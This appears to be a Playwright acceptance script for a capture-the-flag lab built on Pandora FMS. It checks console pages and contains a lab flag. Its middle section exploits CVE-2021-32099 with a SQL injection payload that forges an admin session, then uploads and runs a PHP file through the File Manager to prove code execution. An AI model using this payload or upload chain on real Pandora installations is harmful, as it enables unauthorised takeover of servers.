#!/usr/bin/env python3
import os
from pathlib import Path
from urllib.parse import quote
from playwright.sync_api import sync_playwright

BASE = 'http://pandora.panda.ttp/pandora_console'
WEB_FLAG = 'TTP{pandora_console_event_6d3a91b8e4c2750f}'

def main() -> None:
    with sync_playwright() as p:
        browser = p.chromium.launch(headless=True, args=['--host-resolver-rules=MAP pandora.panda.ttp 127.0.0.1'])
        page = browser.new_page(viewport={'width': 1440, 'height': 1000})
        observed_requests = []
        page.on('request', lambda request: observed_requests.append({'url': request.url, 'method': request.method, 'post_data': request.post_data or ''}))
        response = page.goto(BASE + '/', wait_until='domcontentloaded')
        print('LOGIN HTTP STATUS:', response.status if response else None)
        print('LOGIN FINAL URL:', page.url)
        print('LOGIN TITLE:', page.title())
        html = page.content()
        body = page.locator('body').inner_text()
        print('LOGIN BODY:', body[:6000])
        print('LOGIN HTML:', html[:12000])
        print('LOGIN INPUTS:', page.locator('input').evaluate_all(
            "(nodes) => nodes.map(n => ({name:n.name,type:n.type,id:n.id,visible:!!(n.offsetWidth || n.offsetHeight || n.getClientRects().length)}))"
        ))
        page.screenshot(path='/artifacts/pandora-login-diagnostic.png', full_page=True)
        assert response is not None and response.status == 200, 'Pandora login HTTP response is not 200'
        assert page.locator('input[name="nick"]').count() == 1, 'Pandora login user field missing from rendered HTML'
        assert page.locator('input[name="nick"]:visible').count() == 1, 'Pandora login user field is not visible'
        assert page.locator('input[name="pass"]:visible').count() == 1, 'Pandora login password field missing'
        print('CHECK: product default admin/pandora credentials are rejected')
        page.locator('input[name="nick"]:visible').fill('admin')
        page.locator('input[name="pass"]:visible').fill('pandora')
        with page.expect_navigation(wait_until='domcontentloaded', timeout=15000):
            page.locator('input[name="login_button"]:visible').evaluate(
                "(button) => button.form.requestSubmit(button)"
            )
        page.wait_for_load_state('domcontentloaded')
        page.wait_for_timeout(500)
        assert page.locator('input[name="nick"]:visible').count() == 1, 'default admin/pandora unexpectedly authenticated'
        assert 'Pandora FMS Overview' not in page.locator('body').inner_text(), 'default credentials unexpectedly reached the console'

        admin_password = os.environ.get('PANDORA_ADMIN_PASSWORD')
        assert admin_password, 'PANDORA_ADMIN_PASSWORD is required for the authenticated browser smoke'
        page.locator('input[name="nick"]:visible').fill('admin')
        page.locator('input[name="pass"]:visible').fill(admin_password)
        with page.expect_navigation(wait_until='domcontentloaded', timeout=15000):
            page.locator('input[name="login_button"]:visible').evaluate(
                "(button) => button.form.requestSubmit(button)"
            )
        page.wait_for_load_state('domcontentloaded')
        page.wait_for_timeout(1200)
        body = page.locator('body').inner_text()
        assert 'Pandora FMS Overview' in body, 'randomized administrator login did not reach the Pandora console'
        assert 'logout' in page.content().lower(), 'authenticated navigation/logout control missing'
        print('POST LOGIN REGISTRATION WIZARD COUNT:', page.locator('#registration_wizard').count())
        print('POST LOGIN UI DIALOGS:', page.locator('.ui-dialog').all_inner_texts())

        def visit_page(path, label, expected):
            response = page.goto(BASE + path, wait_until='domcontentloaded')
            assert response is not None and response.status == 200, f'{label} did not return HTTP 200'
            page.wait_for_timeout(350)
            body = page.locator('body').inner_text()
            for value in expected:
                if value not in body:
                    print(f'{label} URL:', page.url)
                    print(f'{label} TITLE:', page.title())
                    print(f'{label} BODY:', body[:6000])
                    raise AssertionError(f'{label} is missing expected content: {value}')
            print(f'{label} REGISTRATION WIZARD COUNT:', page.locator('#registration_wizard').count())
            print(f'PASS: {label}')

        print('CHECK: tactical view, agent details and module monitoring pages')
        visit_page('/index.php?sec=estado&sec2=operation/agentes/tactical', 'Tactical view', ['pandora-core'])
        visit_page('/index.php?sec=estado&sec2=operation/agentes/estado_agente', 'Agent inventory', ['pandora-core', 'edge-router-01', 'db-prod-01'])
        agent_link = page.locator('a[href*="operation/agentes/ver_agente"][href*="id_agente="]').filter(has_text='pandora-core').first
        assert agent_link.count() == 1, 'pandora-core detail link is missing from Agent inventory'
        agent_href = agent_link.get_attribute('href')
        assert agent_href, 'pandora-core detail link has no destination'
        detail_response = page.goto(BASE + '/' + agent_href, wait_until='domcontentloaded')
        assert detail_response is not None and detail_response.status == 200, 'Agent detail page did not return HTTP 200'
        assert 'pandora-core' in page.locator('body').inner_text(), 'Agent detail page does not identify pandora-core'
        print('PASS: Agent detail')
        visit_page('/index.php?sec=view&sec2=operation/agentes/status_monitor&ag_freestring=pandora-core', 'Module monitoring inventory', ['CPU Usage', 'Available Memory'])
        cpu_row = page.locator('tr').filter(has_text='CPU Usage').first
        module_detail_link = cpu_row.locator('a[href*="show_module_detail_dialog"]').first
        assert module_detail_link.count() == 1, 'CPU Usage module history detail link is missing'
        module_detail_link.evaluate('(element) => element.click()')
        page.wait_for_function(
            """() => {
                const dialog = document.querySelector('#monitor_details_window');
                return !!dialog && dialog.innerText.includes('Data') && dialog.innerText.includes('18.4');
            }""",
            timeout=15000,
        )
        module_detail_text = page.locator('#monitor_details_window').inner_text()
        assert 'Data' in module_detail_text, 'module history dialog has no data column'
        assert 'Timestamp' in module_detail_text or 'Time' in module_detail_text, 'module history dialog has no time column'
        assert '18.4' in module_detail_text, 'seeded CPU history sample is missing from module history dialog'
        print('PASS: Module history detail')
        visit_page('/index.php?sec=estado&sec2=operation/snmpconsole/snmp_view', 'SNMP Console', ['SNMP Console'])
        print('CHECK: user and profile management pages')
        visit_page('/index.php?sec=gusuarios&sec2=godmode/users/user_list&tab=user', 'User management', ['User management', 'admin', 'matt', 'daniel'])
        visit_page('/index.php?sec=gusuarios&sec2=godmode/users/profile_list&tab=profile', 'Profile management', ['User management', 'Profiles defined on'])

        print('CHECK: original administrator File Manager page and upload form')
        page.goto(BASE + '/index.php?sec=gsetup&sec2=godmode/setup/file_manager', wait_until='domcontentloaded')
        file_manager_html = page.content()
        if 'Upload Files' not in file_manager_html:
            print('ADMIN FILE MANAGER URL:', page.url)
            print('ADMIN FILE MANAGER TITLE:', page.title())
            print('ADMIN FILE MANAGER BODY:', page.locator('body').inner_text()[:6000])
            print('ADMIN FILE MANAGER HTML:', file_manager_html[:12000])
            raise AssertionError('real administrator cannot access original File Manager')
        real_directory_inputs = page.locator('input[name="real_directory"]')
        directory_inputs = page.locator('input[name="directory"]')
        assert real_directory_inputs.count() >= 1, 'File Manager real directory field missing'
        assert directory_inputs.count() >= 1, 'File Manager relative directory field missing'
        assert real_directory_inputs.first.input_value() == '/var/www/pandora/pandora_console/images', 'File Manager is not browsing the original images directory'
        assert directory_inputs.first.input_value() == 'images', 'File Manager is not using the original images directory as its relative path'
        mimetypes_link = page.locator('a[href*="directory=images/mimetypes"]').filter(has_text='mimetypes').first
        assert mimetypes_link.count() == 1, 'File Manager images/mimetypes directory link is missing'
        mimetypes_link.evaluate('(element) => element.click()')
        page.wait_for_load_state('domcontentloaded')
        assert 'Index of images/mimetypes' in page.locator('body').inner_text(), 'File Manager did not browse into images/mimetypes'
        parent_directory_link = page.locator('a[href*="directory=images&hash2="]').filter(has_text='Parent directory').first
        assert parent_directory_link.count() == 1, 'File Manager parent directory link is missing'
        parent_directory_link.evaluate('(element) => element.click()')
        page.wait_for_load_state('domcontentloaded')
        assert 'Index of images' in page.locator('body').inner_text(), 'File Manager did not return to the images directory'
        print('PASS: File Manager directory browsing')

        page.goto(BASE + '/index.php?sec=gsetup&sec2=godmode/setup/file_manager', wait_until='domcontentloaded')
        file_manager_html = page.content()
        if 'Upload Files' not in file_manager_html:
            print('ADMIN FILE MANAGER URL:', page.url)
            print('ADMIN FILE MANAGER TITLE:', page.title())
            print('ADMIN FILE MANAGER BODY:', page.locator('body').inner_text()[:6000])
            print('ADMIN FILE MANAGER HTML:', file_manager_html[:12000])
            raise AssertionError('real administrator cannot access original File Manager')

        print('CHECK: CVE-2021-32099 forges an administrator session without using the randomized password')
        forged_context = browser.new_context(viewport={'width': 1440, 'height': 1000})
        forged_page = forged_context.new_page()
        admin_payload = "' UNION SELECT 1,2,'id_usuario|s:5:\"admin\";'-- -"
        sqli_response = forged_page.goto(
            BASE + '/include/chart_generator.php?session_id=' + quote(admin_payload, safe=''),
            wait_until='domcontentloaded',
        )
        assert sqli_response is not None and sqli_response.status == 200, 'SQLi session forgery did not return HTTP 200'
        forged_page.goto(BASE + '/index.php?sec=gsetup&sec2=godmode/setup/file_manager', wait_until='domcontentloaded')
        forged_file_manager_html = forged_page.content()
        if 'Upload Files' not in forged_file_manager_html:
            print('FORGED FILE MANAGER URL:', forged_page.url)
            print('FORGED FILE MANAGER TITLE:', forged_page.title())
            print('FORGED FILE MANAGER BODY:', forged_page.locator('body').inner_text()[:6000])
            print('FORGED FILE MANAGER HTML:', forged_file_manager_html[:12000])
            raise AssertionError('forged administrator session cannot access File Manager')

        print('CHECK: original File Manager uploads a PHP file that executes as Matt')
        upload_form = forged_page.locator('form').filter(
            has=forged_page.locator('input[name="upload_file_or_zip"][value="1"], input[name="upload_file"][value="1"]')
        ).first
        assert upload_form.count() == 1, 'original File Manager upload form missing'
        upload_form.locator('input[type="file"][name="file"]').set_input_files({
            'name': 'ttp-pandora-browser-check.php',
            'mimeType': 'image/png',
            'buffer': b"<?php echo 'FILEMANAGER-PHP-EXECUTED:' . (function_exists('posix_geteuid') ? posix_geteuid() : getmyuid()); ?>",
        })
        with forged_page.expect_navigation(wait_until='domcontentloaded', timeout=15000):
            upload_form.evaluate('(form) => form.submit()')
        upload_response = forged_page.goto(BASE + '/images/ttp-pandora-browser-check.php', wait_until='domcontentloaded')
        assert upload_response is not None and upload_response.status == 200, 'uploaded PHP file is not reachable'
        assert 'FILEMANAGER-PHP-EXECUTED:1000' in forged_page.locator('body').inner_text(), 'File Manager PHP did not execute in the Matt context'
        forged_context.close()

        page.goto(BASE + '/index.php?sec=estado&sec2=operation/agentes/estado_agente', wait_until='domcontentloaded')
        assert 'pandora-core' in page.locator('body').inner_text(), 'agent inventory did not render seeded agents'

        event_ajax = []

        def capture_event_response(response):
            request = response.request
            post_data = request.post_data or ''
            if request.resource_type in ('xhr', 'fetch') and (
                'operation/events/events' in request.url or 'get_events' in post_data
            ):
                try:
                    payload = response.text()
                except Exception as error:
                    payload = f'<response body unavailable: {error}>'
                event_ajax.append({
                    'url': request.url,
                    'method': request.method,
                    'post_data': post_data[:2000],
                    'status': response.status,
                    'body': payload[:8000],
                })

        page.on('response', capture_event_response)
        with page.expect_response(
            lambda response: response.request.resource_type in ('xhr', 'fetch')
            and (
                'operation/events/events' in response.request.url
                or 'get_events' in (response.request.post_data or '')
            ),
            timeout=20000,
        ) as event_response_info:
            page.goto(BASE + '/index.php?sec=eventos&sec2=operation/events/events', wait_until='domcontentloaded')

        event_response = event_response_info.value
        print('EVENT AJAX STATUS:', event_response.status)
        print('EVENT AJAX BODY:', event_response.text()[:8000])
        page.wait_for_function(
            """(flag) => {
                const body = document.querySelector('#events tbody');
                return !!body && body.innerText.includes(flag);
            }""",
            arg=WEB_FLAG,
            timeout=15000,
        )
        event_table = page.locator('#events tbody').inner_text()
        print('EVENT TABLE ROWS:', event_table[:6000])
        assert WEB_FLAG in event_table, 'Web Flag event is not visible in the rendered Events table'
        assert page.locator('select[name="response_id"] option[value="1"]').count() == 1, 'original Ping to host event response is missing'
        flag_event_link = page.locator('#events tbody a').filter(has_text=WEB_FLAG).first
        assert flag_event_link.count() == 1, 'Web Flag event detail link is missing'
        flag_event_link.evaluate('(element) => element.click()')
        page.wait_for_function(
            """() => {
                const dialog = document.querySelector('#event_details_window');
                return !!dialog && dialog.innerText.includes('General') && dialog.innerText.includes('Details');
            }""",
            timeout=15000,
        )
        event_detail_text = page.locator('#event_details_window').inner_text()
        assert 'General' in event_detail_text and 'Details' in event_detail_text, 'original Event detail tabs are missing'
        assert page.locator('.ui-dialog-title').filter(has_text=WEB_FLAG).count() >= 1, 'Event detail dialog title does not identify the Web Flag event'
        print('PASS: Event detail modal')

        page.goto(BASE + '/index.php?sec=reporting&sec2=operation/reporting/reporting_viewer&id=1', wait_until='domcontentloaded')
        assert 'Daily Infrastructure Summary' in page.locator('body').inner_text(), 'normal report inventory did not render'
        print('REPORT FINAL URL:', page.url)
        print('REPORT REGISTRATION WIZARD COUNT:', page.locator('#registration_wizard').count())
        print('REPORT REGISTRATION TEXT COUNT:', page.get_by_text('Keep this Pandora FMS console up to date', exact=False).count())
        print('REPORT UI DIALOGS:', page.locator('.ui-dialog').all_inner_texts())
        print('REPORT IFRAMES:', page.locator('iframe').evaluate_all("(nodes) => nodes.map(n => n.src)"))
        frame_evidence = []
        for frame in page.frames:
            try:
                frame_evidence.append({
                    'url': frame.url,
                    'registration_wizard_count': frame.locator('#registration_wizard').count(),
                    'registration_text_count': frame.get_by_text('Keep this Pandora FMS console up to date', exact=False).count(),
                })
            except Exception as error:
                frame_evidence.append({'url': frame.url, 'error': str(error)})
        print('REPORT FRAME EVIDENCE:', frame_evidence)
        print('REPORT UPDATE MANAGER REQUESTS:', [request for request in observed_requests if any(term in (request['url'] + ' ' + request['post_data']).lower() for term in ('update_manager', 'um_client', 'register', 'registration'))][-80:])
        print('REPORT AJAX POST REQUESTS:', [request for request in observed_requests if request['method'] == 'POST' and 'ajax.php' in request['url']][-80:])
        print('REPORT INLINE REGISTRATION SCRIPTS:', page.locator('script:not([src])').evaluate_all("(nodes) => nodes.map(n => n.textContent).filter(text => /registration_wizard|register_update_manager|update_manager/i.test(text)).map(text => text.slice(0, 2500))"))
        print('REPORT REGISTRATION PARENT:', page.locator('#registration_wizard').evaluate("(el) => el.parentElement ? el.parentElement.outerHTML.slice(0, 6000) : ''"))
        print('REPORT UM ASSETS:', {
            'scripts': page.locator('script[src]').evaluate_all("(nodes) => nodes.map(n => n.src).filter(src => /umc|update.manager|register/i.test(src))"),
            'styles': page.locator('link[rel="stylesheet"]').evaluate_all("(nodes) => nodes.map(n => n.href).filter(href => /um|update.manager|register/i.test(href))"),
        })
        if page.locator('#registration_wizard').count():
            print('REPORT REGISTRATION HTML:', page.locator('#registration_wizard').evaluate('(el) => el.outerHTML.slice(0, 5000)'))
        page.screenshot(path='/artifacts/pandora-console-acceptance.png', full_page=True)
        print('PASS: Pandora login, tactical view, agent detail, module inventory/history, SNMP console, user/profile management, File Manager browsing/upload, event list/detail and report inventory browser workflows')
        browser.close()

if __name__ == '__main__':
    main()
